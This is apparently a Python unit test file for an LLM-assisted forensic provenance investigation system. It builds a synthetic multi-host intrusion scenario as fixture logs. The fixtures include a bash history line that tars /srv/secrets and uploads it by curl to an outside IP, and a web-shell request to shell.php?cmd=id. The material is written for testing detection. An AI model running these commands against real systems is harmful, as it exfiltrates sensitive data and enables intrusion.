"""V6 混合主动调查架构单元测试：Stage 1 跨源缝合、Panorama 全景、8-Tool 工具箱、自主调查官、可查证审计官与空场景导出。"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from submission_agent.provenance.agents.model_client import MockModelBackend, ModelClient
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import AppConfig, BudgetConfig, ModelConfig, load_config
from submission_agent.provenance.detection.engine import run_rule_detection
from submission_agent.provenance.detection.features import compute_edge_features
from submission_agent.provenance.investigation.panorama import build_scenario_panorama
from submission_agent.provenance.investigation.runner import run_investigative_workflow
from submission_agent.provenance.investigation.toolbox import InvestigationToolbox
from submission_agent.provenance.storage.builder import build_scenario_db
from submission_agent.provenance.storage.repository import ProvenanceRepository
from submission_agent.provenance.tracing.templates import RELATION_EXPANSION_TABLE


def _make_multihost_scenario(root: Path) -> tuple[Path, set[str]]:
    """构造涵盖 Windows + Linux + Zeek + web_access + bash_history + 跨主机横向 + 外传的微型多主机场景。"""
    sc_dir = root / "S_MULTI"
    data_dir = sc_dir / "data"
    (data_dir / "wks-01").mkdir(parents=True)
    (data_dir / "app-lnx-02" / "bash_history").mkdir(parents=True)
    (data_dir / "NET").mkdir(parents=True)

    # 1) DHCP 租约（建立 wks-01=10.20.20.10, app-lnx-02=10.20.30.12）
    dhcp_lines = [
        json.dumps(
            {
                "ts": 1717000000.0,
                "uids": ["CDHCP1"],
                "assigned_addr": "10.20.20.10",
                "host_name": "wks-01",
                "domain": "example.local",
                "lease_time": 86400,
                "mac": "00:11:22:33:44:01",
            }
        ),
        json.dumps(
            {
                "ts": 1717000001.0,
                "uids": ["CDHCP2"],
                "assigned_addr": "10.20.30.12",
                "host_name": "app-lnx-02",
                "domain": "example.local",
                "lease_time": 86400,
                "mac": "00:11:22:33:44:02",
            }
        ),
    ]
    (data_dir / "NET" / "dhcp.json").write_text("\n".join(dhcp_lines) + "\n", encoding="utf-8")

    # 2) wks-01 ECAR: 启动恶意载荷 -> 出站横向 SSH 连 app-lnx-02 (10.20.30.12:22) -> 退出
    wks_ecar = [
        json.dumps(
            {
                "id": "ec-wks-1",
                "hostname": "wks-01.example.local",
                "timestamp": "2024-05-29T16:28:20.000000Z",
                "object": "PROCESS",
                "action": "CREATE",
                "actorID": "uuid-explorer",
                "objectID": "uuid-dropper",
                "pid": 1000,
                "ppid": 500,
                "principal": "EXAMPLE\\alice",
                "properties": {
                    "parent_image_path": "C:\\Windows\\explorer.exe",
                    "image_path": "C:\\Users\\Public\\loader.exe",
                    "command_line": "C:\\Users\\Public\\loader.exe --target 10.20.30.12",
                    "pid": 2001,
                    "ppid": 1000,
                },
            }
        ),
        json.dumps(
            {
                "id": "ec-wks-2",
                "hostname": "wks-01.example.local",
                "timestamp": "2024-05-29T16:28:25.000000Z",
                "object": "FLOW",
                "action": "START",
                "actorID": "uuid-dropper",
                "objectID": "flow-ssh-1",
                "pid": 2001,
                "principal": "EXAMPLE\\alice",
                "properties": {
                    "image_path": "C:\\Users\\Public\\loader.exe",
                    "src_ip": "10.20.20.10",
                    "src_port": 51234,
                    "dest_ip": "10.20.30.12",
                    "dest_port": 22,
                    "l4protocol": 6,
                    "direction": "outbound",
                },
            }
        ),
        json.dumps(
            {
                "id": "ec-wks-3",
                "hostname": "wks-01.example.local",
                "timestamp": "2024-05-29T16:29:10.000000Z",
                "object": "PROCESS",
                "action": "TERMINATE",
                "actorID": "uuid-dropper",
                "objectID": "uuid-dropper",
                "pid": 2001,
                "principal": "EXAMPLE\\alice",
                "properties": {"image_path": "C:\\Users\\Public\\loader.exe"},
            }
        ),
    ]
    (data_dir / "wks-01" / "ecar.json").write_text("\n".join(wks_ecar) + "\n", encoding="utf-8")

    # 3) Zeek conn.json & http.json: 跨主机 SSH 流 + 外传大上行 HTTP 流 + web 访问流
    conn_lines = [
        json.dumps(
            {
                "ts": 1717000105.0,
                "uid": "CSSH01",
                "id.orig_h": "10.20.20.10",
                "id.orig_p": 51234,
                "id.resp_h": "10.20.30.12",
                "id.resp_p": 22,
                "proto": "tcp",
                "duration": 30.0,
                "orig_bytes": 1200,
                "resp_bytes": 2400,
                "conn_state": "SF",
            }
        ),
        json.dumps(
            {
                "ts": 1717000140.0,
                "uid": "CEXF01",
                "id.orig_h": "10.20.30.12",
                "id.orig_p": 48800,
                "id.resp_h": "198.51.100.77",
                "id.resp_p": 8443,
                "proto": "tcp",
                "duration": 12.0,
                "orig_bytes": 850000,
                "resp_bytes": 420,
                "conn_state": "SF",
            }
        ),
        json.dumps(
            {
                "ts": 1717000090.0,
                "uid": "CWEB01",
                "id.orig_h": "203.0.113.55",
                "id.orig_p": 41111,
                "id.resp_h": "10.20.30.12",
                "id.resp_p": 80,
                "proto": "tcp",
                "duration": 0.5,
                "orig_bytes": 400,
                "resp_bytes": 900,
                "conn_state": "SF",
            }
        ),
    ]
    (data_dir / "NET" / "conn.json").write_text("\n".join(conn_lines) + "\n", encoding="utf-8")

    http_lines = [
        json.dumps(
            {
                "ts": 1717000090.1,
                "uid": "CWEB01",
                "id.orig_h": "203.0.113.55",
                "id.orig_p": 41111,
                "id.resp_h": "10.20.30.12",
                "id.resp_p": 80,
                "method": "POST",
                "host": "app-lnx-02.example.local",
                "uri": "/upload/shell.php?cmd=id",
                "status_code": 200,
            }
        ),
    ]
    (data_dir / "NET" / "http.json").write_text("\n".join(http_lines) + "\n", encoding="utf-8")

    # 4) app-lnx-02 web_access.log + syslog.log (SSH login from 10.20.20.10) + bash_history (tar & curl exfil)
    (data_dir / "app-lnx-02" / "web_access.log").write_text(
        '203.0.113.55 - - [29/May/2024:16:28:10 +0000] "POST /upload/shell.php?cmd=id HTTP/1.1" 200 512 "-" "curl/8.0"\n',
        encoding="utf-8",
    )
    (data_dir / "app-lnx-02" / "syslog.log").write_text(
        "<38>1 2024-05-29T16:28:26.000Z app-lnx-02 sshd 2201 - - Accepted password for alice from 10.20.20.10 port 51234 ssh2\n",
        encoding="utf-8",
    )
    (data_dir / "app-lnx-02" / "bash_history" / "alice.bash_history").write_text(
        "#1717000125\ntar -czf /tmp/loot.tar.gz /srv/secrets\n"
        "#1717000139\ncurl -s -T /tmp/loot.tar.gz https://198.51.100.77:8443/up\n",
        encoding="utf-8",
    )

    # 5) 构建精确 Label_Index.json（1-based linenumber）
    index: dict[str, dict[str, Any]] = {}
    pid_seq = 1

    def _add(rel_fp: str, n_lines: int) -> None:
        nonlocal pid_seq
        for ln in range(1, n_lines + 1):
            index[f"pr-multi-{pid_seq:04d}"] = {"filepath": rel_fp, "linenumber": ln}
            pid_seq += 1

    _add("data/NET/dhcp.json", 2)
    _add("data/wks-01/ecar.json", 3)
    _add("data/NET/conn.json", 3)
    _add("data/NET/http.json", 1)
    _add("data/app-lnx-02/web_access.log", 1)
    _add("data/app-lnx-02/syslog.log", 1)
    _add("data/app-lnx-02/bash_history/alice.bash_history", 2)

    (sc_dir / "Label_Index.json").write_text(json.dumps(index, indent=2), encoding="utf-8")
    return sc_dir, set(index.keys())


def test_v6_stage1_stitching_panorama_and_toolbox(tmp_path: Path) -> None:
    """验证 Stage 1 DHCP 回填 + NETWORK_TO_AUTH + web/http 缝合 + Panorama + 全部 8 个 DFIR 工具。"""
    sc_dir, _valid_pids = _make_multihost_scenario(tmp_path)
    build_dir = tmp_path / "build"
    cfg = AppConfig()
    cfg.detection.enable_external_kb = False

    rep = build_scenario_db(sc_dir, build_dir, config=cfg, enable_fts5=False, run_benchmark=False)
    assert rep.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"

    run_rule_detection(db_path, feature_version=cfg.detection.feature_version, enable_external_kb=False, persist=True)
    compute_edge_features(db_path, feature_version=cfg.detection.feature_version, persist=True, top_k_per_relation=0)

    # 1) 验证新增 12 种关系全部注册在 templates.py
    for rel in (
        "CREATE_SERVICE",
        "SCHEDULED_TASK",
        "WMI_EVENT",
        "LOG_CLEARED",
        "DEFENSE_IMPAIRMENT",
        "PIPE_EVENT",
        "SHARE_ACCESS",
        "ALERT_EVENT",
        "ACCOUNT_CHANGE",
        "ACCOUNT_ENUM",
    ):
        assert rel in RELATION_EXPANSION_TABLE

    with ProvenanceRepository(db_path) as repo:
        # 2) 验证 Zeek 流已通过 DHCP 回填 host_id，且 NETWORK_TO_AUTH & web<->http SAME_FLOW 缝合生效
        net_edges = repo._conn.execute(
            "SELECT edge_id, host_id FROM edges WHERE relation = 'NETWORK_CONNECT';"
        ).fetchall()
        assert len(net_edges) == 3
        assert all(r["host_id"] is not None for r in net_edges)

        link_types = {
            str(r["link_type"])
            for r in repo._conn.execute("SELECT DISTINCT link_type FROM edge_links;").fetchall()
        }
        assert "NETWORK_TO_AUTH" in link_types
        assert "SAME_FLOW" in link_types

        # 3) 验证 Stage 2A 全景简报同时涵盖两台主机、跨主机矩阵与大上行外传候选
        pan = build_scenario_panorama(db_path, feature_version=cfg.detection.feature_version)
        assert pan.host_count == 2
        assert "wks-01" in pan.text
        assert "app-lnx-02" in pan.text
        assert "CROSS-HOST ACTIVITY MATRIX" in pan.text
        assert "[EXFIL_CAND]" in pan.text
        assert len(pan.referenced_edge_ids) >= 4

        # 4) 验证全部 8 个 DFIR 工具均可正常工作并打通弱关联（bash_history / web_access / 跨主机）
        tb = InvestigationToolbox(repo, feature_version=cfg.detection.feature_version)

        r_search = tb.execute("search_events", {"keyword": "loot.tar.gz"})
        assert r_search.ok and len(r_search.edge_ids) == 2
        # 参数别名与解码路径回归测试（避免 CommandDecodeResult.lower AttributeError）
        r_alias = tb.execute("search_events", {"event_type": "SPAWN", "text": "nonexistent_encoded_kw"})
        assert r_alias.ok and r_alias.error is None

        r_tl = tb.execute("get_host_timeline", {"host": "app-lnx-02", "exclude_ambient": False})
        assert r_tl.ok and len(r_tl.edge_ids) >= 4  # web_access + syslog LOGIN + 2 bash_history + exfil

        r_xh = tb.execute("get_cross_host_activity", {"host_or_ip": "wks-01", "direction": "out"})
        assert r_xh.ok and any("TARGET_LANDING" in ln for ln in r_xh.lines)

        spawn_row = repo._conn.execute("SELECT edge_id FROM edges WHERE relation = 'SPAWN' LIMIT 1;").fetchone()
        assert spawn_row is not None
        r_pt = tb.execute("get_process_tree", {"edge_id": int(spawn_row["edge_id"])})
        assert r_pt.ok and len(r_pt.edge_ids) >= 2  # SPAWN + CONNECT_ATTEMPT + TERMINATE

        r_sess = tb.execute("get_session_activity", {"user": "alice", "host": "app-lnx-02"})
        assert r_sess.ok and len(r_sess.edge_ids) >= 2  # LOGIN + bash_history
        # 非数字 session_id 名称容错兜底测试（如模型传入 session_id="loader" 或 "bash"）
        r_sess_fb = tb.execute("get_session_activity", {"host": "wks-01", "session_id": "loader"})
        assert r_sess_fb.ok and len(r_sess_fb.edge_ids) >= 1

        flow_row = repo._conn.execute("SELECT edge_id FROM edges WHERE relation = 'HTTP_REQUEST' LIMIT 1;").fetchone()
        assert flow_row is not None
        r_fl = tb.execute("get_flow_context", {"edge_id": int(flow_row["edge_id"])})
        assert r_fl.ok and len(r_fl.edge_ids) >= 2  # HTTP_REQUEST + NETWORK_CONNECT + web_access

        r_fh = tb.execute("get_file_history", {"path_substr": "nonexistent.bin"})
        assert r_fh.ok
        r_fh_alias = tb.execute("get_file_history", {"file": "nonexistent.bin", "physical_id": "F999999"})
        assert r_fh_alias.ok

        r_raw = tb.execute("get_raw_record", {"edge_id": int(spawn_row["edge_id"])})
        assert r_raw.ok and "loader.exe" in "\n".join(r_raw.lines)


def test_v6_investigative_workflow_attack_and_benign_empty(tmp_path: Path) -> None:
    """验证 V6 端到端闭环：攻击场景（含过滤幻觉 ID）与纯良性 0 攻击场景（合法空输出）。"""
    sc_dir, valid_pids = _make_multihost_scenario(tmp_path)
    build_dir = tmp_path / "build"
    cfg = AppConfig()
    cfg.detection.enable_external_kb = False
    cfg.workflow.mode = "investigative"
    cfg.export.enable_llm_ta_tagger = False

    rep = build_scenario_db(sc_dir, build_dir, config=cfg, enable_fts5=False, run_benchmark=False)
    assert rep.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"
    run_rule_detection(db_path, feature_version=cfg.detection.feature_version, enable_external_kb=False, persist=True)
    compute_edge_features(db_path, feature_version=cfg.detection.feature_version, persist=True, top_k_per_relation=0)

    with ProvenanceRepository(db_path) as repo:
        spawn_eid = int(repo._conn.execute("SELECT edge_id FROM edges WHERE relation='SPAWN' LIMIT 1;").fetchone()["edge_id"])
        login_eid = int(repo._conn.execute("SELECT edge_id FROM edges WHERE relation='LOGIN' LIMIT 1;").fetchone()["edge_id"])
        bash_eids = [int(r["edge_id"]) for r in repo._conn.execute("SELECT edge_id FROM edges WHERE relation='EXEC_COMMAND_OBSERVED' ORDER BY start_us;").fetchall()]

    # Case 1: 攻击场景 — 调查官 2 轮（1 轮工具查证 + 1 轮交卷），审计官 1 轮裁决并夹带伪造边/伪造 PID 检验零幻觉过滤
    call_idx = {"n": 0}

    def _attack_handler(messages: list[dict[str, str]], _max_t: Any, _eff: Any) -> dict[str, Any]:
        call_idx["n"] += 1
        sys_txt = messages[0]["content"]
        if "investigator-v1" in sys_txt:
            if call_idx["n"] == 1:
                return {
                    "thought": "追查 loader.exe 进程树与跨主机落点",
                    "done": False,
                    "tool_calls": [
                        {"tool": "get_process_tree", "args": {"edge_id": spawn_eid}},
                        {"tool": "get_cross_host_activity", "args": {"host_or_ip": "wks-01", "direction": "out"}},
                        {"tool": "search_events", "args": {"keyword": "loot.tar.gz"}},
                    ],
                    "working_hypotheses": ["wks-01 横向移动至 app-lnx-02 并打包外传"],
                }
            return {
                "thought": "证据链闭环",
                "done": True,
                "verdict": "ATTACK_FOUND",
                "summary": "wks-01 执行载荷并 SSH 横向至 app-lnx-02 打包外传",
                "attack_steps": [
                    {"step_id": "S1", "host": "wks-01", "tactic": "TA0002", "edge_ids": [spawn_eid, 999999], "confidence": "HIGH", "description": "执行恶意载荷"},
                    {"step_id": "S2", "host": "app-lnx-02", "tactic": "TA0008", "edge_ids": [login_eid], "confidence": "HIGH", "description": "跨主机 SSH 横向登录"},
                    {"step_id": "S3", "host": "app-lnx-02", "tactic": "TA0010", "edge_ids": bash_eids, "confidence": "HIGH", "description": "打包并外传敏感数据"},
                ],
                "refuted_leads": [],
            }
        # VerifyingAuditor
        return {
            "thought": "经核查全部三步证据确凿",
            "done": True,
            "verdict": "ATTACK_FOUND",
            "summary": "确认跨主机横向与外传攻击链",
            "confirmed_attack_edge_ids": [spawn_eid, login_eid, *bash_eids, 888888],
            "attack_steps": [
                {"step_id": "S1", "tactic": "TA0002", "edge_ids": [spawn_eid], "key_evidence_ids": ["pr-fake-hallucinated"], "confidence": "HIGH", "description": "恶意载荷执行"},
                {"step_id": "S2", "tactic": "TA0008", "edge_ids": [login_eid], "confidence": "HIGH", "description": "SSH 横向登录"},
                {"step_id": "S3", "tactic": "TA0010", "edge_ids": bash_eids, "confidence": "HIGH", "description": "外传数据"},
                {"step_id": "S4", "tactic": "TA0011", "edge_ids": [spawn_eid], "confidence": "HIGH", "description": "无网络边的幻觉C2应被确定性拦截"},
            ],
            "removed_reasons": [],
        }

    bm = BudgetManager(cfg.budget, cfg.model)
    client = ModelClient.from_env(cfg.model, bm, mock_backend=MockModelBackend(_attack_handler))
    pred_path = tmp_path / "wf_attack" / "predict.json"
    out = run_investigative_workflow(
        db_path,
        tmp_path / "wf_attack" / "run.sqlite",
        model_client=client,
        run_id="r_attack",
        config=cfg,
        prediction_output_path=pred_path,
        valid_physical_ids=valid_pids,
    )
    assert out["stop_reason"] == "COMPLETE"
    pred_doc = json.loads(pred_path.read_text(encoding="utf-8"))
    assert set(pred_doc.keys()) == {"ta_physical_ids", "physical_id_set"}
    assert set(pred_doc["ta_physical_ids"].keys()) == {"TA0002", "TA0008", "TA0010"}
    assert "pr-fake-hallucinated" not in pred_doc["physical_id_set"]
    assert all(p in valid_pids for p in pred_doc["physical_id_set"])
    # 确认 _attach_confirmed_process_terminates 自动补回了 loader.exe 的同实例 TERMINATE 物理证据
    assert len(pred_doc["physical_id_set"]) >= 5
    with ProvenanceRepository(db_path) as repo:
        term_row = repo._conn.execute("SELECT edge_id FROM edges WHERE relation='TERMINATE' LIMIT 1;").fetchone()
        assert term_row is not None
        term_pids = {ev["physical_id"] for ev in repo.get_evidence(int(term_row["edge_id"]))["items"]}
        assert term_pids & set(pred_doc["physical_id_set"])
        # TERMINATE 不得污染 TA0002 Top-3 证据
        assert not (term_pids & set(pred_doc["ta_physical_ids"]["TA0002"]))

    # Case 2: 纯良性 0 攻击场景 -> 合法空 predict.json
    def _benign_handler(messages: list[dict[str, str]], _max_t: Any, _eff: Any) -> dict[str, Any]:
        sys_txt = messages[0]["content"]
        if "investigator-v1" in sys_txt:
            return {
                "thought": "全部线索经核查均为正常运维",
                "done": True,
                "verdict": "BENIGN_NO_ATTACK",
                "summary": "无真实攻击",
                "attack_steps": [],
                "refuted_leads": ["常规管理活动"],
            }
        return {
            "thought": "独立复核确认无真实攻击",
            "done": True,
            "verdict": "BENIGN_NO_ATTACK",
            "summary": "纯良性场景",
            "confirmed_attack_edge_ids": [],
            "attack_steps": [],
            "removed_reasons": [],
        }

    client2 = ModelClient.from_env(cfg.model, bm, mock_backend=MockModelBackend(_benign_handler))
    pred_benign = tmp_path / "wf_benign" / "predict.json"
    out2 = run_investigative_workflow(
        db_path,
        tmp_path / "wf_benign" / "run.sqlite",
        model_client=client2,
        run_id="r_benign",
        config=cfg,
        prediction_output_path=pred_benign,
        valid_physical_ids=valid_pids,
    )
    assert out2["stop_reason"] == "COMPLETE"
    benign_doc = json.loads(pred_benign.read_text(encoding="utf-8"))
    assert benign_doc == {"ta_physical_ids": {}, "physical_id_set": []}


def test_v6_model_routing_and_elastic_budget() -> None:
    """验证 V6 路由：investigate 用 deepseek-v4.1-flash(low) 开启思考，investigate_complex 用 glm-5.3(low)，弹性预算生效。"""
    cfg = load_config()
    assert cfg.workflow.mode == "investigative"
    assert cfg.budget.scenario_cost_elastic_factor == 1.8

    bm = BudgetManager(cfg.budget, cfg.model)
    alloc1 = bm.allocate_scenario(
        "B1",
        remaining_scenarios=21,
        pass_index=1,
        parallel_slots=6,
        cost_remaining_scenarios=21,
        total_scenarios=21,
    )
    # 弹性系数 1.8x：21 场景均摊 0.857 -> 弹性上限 ~1.543 元，不再被死卡在 0.857
    assert alloc1.cost_limit_cny > 1.50
    assert alloc1.cost_limit_cny <= cfg.budget.global_soft_cost_cny

    client = ModelClient(
        model_config=ModelConfig(enable_tiered_routing=True, reasoning_effort="low"),
        budget=bm,
        backend=MockModelBackend(),
        available=True,
        wire_model="glm-5.3-flash",
        available_models={
            "glm-5.3-flash": "glm-5.3-flash",
            "glm-5.3": "glm-5.3",
            "deepseek-v4.1-flash": "deepseek-v4.1-flash",
        },
    )
    c_inv = client._build_stage_candidates(
        stage="investigate",
        scenario="B1",
        scenario_cost_cap=alloc1.cost_limit_cny,
        est_prompt=8000,
        est_output=1200,
        requested_effort=None,
    )
    # investigate 必须开启思考 ("low")，绝不再是 "none"
    assert c_inv[0][0] == "deepseek-v4.1-flash"
    assert c_inv[0][2] == "low"

    c_cplx = client._build_stage_candidates(
        stage="investigate_complex",
        scenario="B1",
        scenario_cost_cap=alloc1.cost_limit_cny,
        est_prompt=8000,
        est_output=1200,
        requested_effort=None,
    )
    assert c_cplx[0][0] == "glm-5.3"
    assert c_cplx[0][2] == "low"

    # 确认环境变量可随时切回 legacy 模式做 A/B 对照
    cfg_leg = load_config(env={"PROVENANCE_WORKFLOW_MODE": "legacy"})
    assert cfg_leg.workflow.mode == "legacy"
    _ = BudgetConfig()
